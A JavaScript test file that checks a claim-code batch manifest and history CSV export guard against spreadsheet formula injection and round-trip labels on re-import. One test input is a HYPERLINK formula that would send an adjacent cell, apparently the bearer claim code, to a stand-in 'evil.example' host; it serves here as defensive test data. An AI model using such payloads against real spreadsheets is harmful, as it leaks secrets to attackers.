// Sisir67: CSV formula guard on manifest + history. Before
// (measured): closeout receipt guarded labels since sisir13, but
// batch manifest (bearer claim codes inside) and history CSV wrote
// "=2+5" / "+2+5" / "@SUM(1+1)" / tab+"=2+5" raw -- opening the
// manifest in a spreadsheet ran the label as a formula beside the
// code column. After: one shared guardCsvCell/unguardCsvCell pair;
// re-import (recovery + closeout) strips exactly one apostrophe.
import { test } from "node:test";
import assert from "node:assert/strict";
import { parseBatchList, batchManifestCsv, guardCsvCell,
  unguardCsvCell } from "../web/batch.js";
import { historyCsv } from "../web/history.js";
import { parseRecoveryCsv } from "../web/recovery.js";
import { parseManifestCloseout, closeoutReceiptCsv } from "../web/closeout.js";

const env = (label) => [{ label, amount: "50", asset: "XLM", claimId: 7,
  status: "open", link: "https://x.example/claim.html#v.7." + "A".repeat(24),
  code: "123456", activationTx: "a".repeat(64),
  activationAddress: "G" + "A".repeat(55) }];

test("manifest + history guard every formula start", () => {
  for (const lab of ["=2+5", "+2+5", "@SUM(1+1)", "-2+5", "\t=2+5", "  =2+5"]) {
    const m = batchManifestCsv(env(lab)).split("\n")[1];
    assert.ok(m.startsWith("'"), `${JSON.stringify(lab)} -> ${m}`);
    assert.ok(!/(^|,)[=+@]/.test(m), m);
    const h = historyCsv([{ id: 7, label: lab, amount: "50", status: "open" }])
      .split("\n")[1];
    assert.ok(h.startsWith("7,'"), `${JSON.stringify(lab)} -> ${h}`);
  }
  // reachable from a real pasted batch list, not just fixtures
  const p = parseBatchList("=2+5, 50\nIbu Sari, 25", "XLM");
  assert.deepEqual(p.errors, []);
  assert.ok(batchManifestCsv(env(p.rows[0].label)).includes("\n'=2+5,50,"));
});

test("re-import restores label byte-for-byte (recovery + closeout)", () => {
  for (const lab of ["=2+5", "-Budi", "'=2+5", "''=2+5", "Ibu Sari"]) {
    const csv = batchManifestCsv(env(lab));
    const rec = parseRecoveryCsv(csv);
    assert.deepEqual(rec.errors, [], lab);
    assert.equal(rec.rows[0].label, lab);
    assert.equal(rec.droppedCodes, 1); // codes still dropped, never stored
    const co = parseManifestCloseout(csv);
    assert.deepEqual(co.errors, [], lab);
    assert.equal(co.entries[0].label, lab);
  }
  // pre-sisir67 unguarded manifest still imports, label untouched
  const legacy = batchManifestCsv(env("Ibu Sari")).replace("Ibu Sari", "=2+5");
  assert.equal(parseRecoveryCsv(legacy).rows[0].label, "=2+5");
});

test("quoted hyperlink label guarded and round-trips", () => {
  const lab = '=HYPERLINK("https://evil.example/?c="&I2)';
  const csv = batchManifestCsv(env(lab));
  assert.ok(csv.split("\n")[1].startsWith('"\'=HYPERLINK('), csv);
  assert.equal(parseRecoveryCsv(csv).rows[0].label, lab);
});

test("normal labels byte-identical; receipt shares the guard (control)", () => {
  assert.equal(guardCsvCell("Ibu Sari"), "Ibu Sari");
  assert.equal(guardCsvCell("Sari, Ibu"), '"Sari, Ibu"');
  assert.equal(unguardCsvCell("Ibu Sari"), "Ibu Sari");
  assert.equal(unguardCsvCell("'Ibu"), "'Ibu"); // apostrophe name untouched
  const receipt = closeoutReceiptCsv({ rows: [{ id: 7, label: "=2+5",
    asset: "XLM", stage: "reclaimed", amount: "50" }] });
  assert.ok(receipt.split("\n")[1].startsWith("7,'=2+5,"), receipt);
  assert.ok(batchManifestCsv(env("Ibu Sari")).split("\n")[1]
    .startsWith("Ibu Sari,50,XLM,"));
});
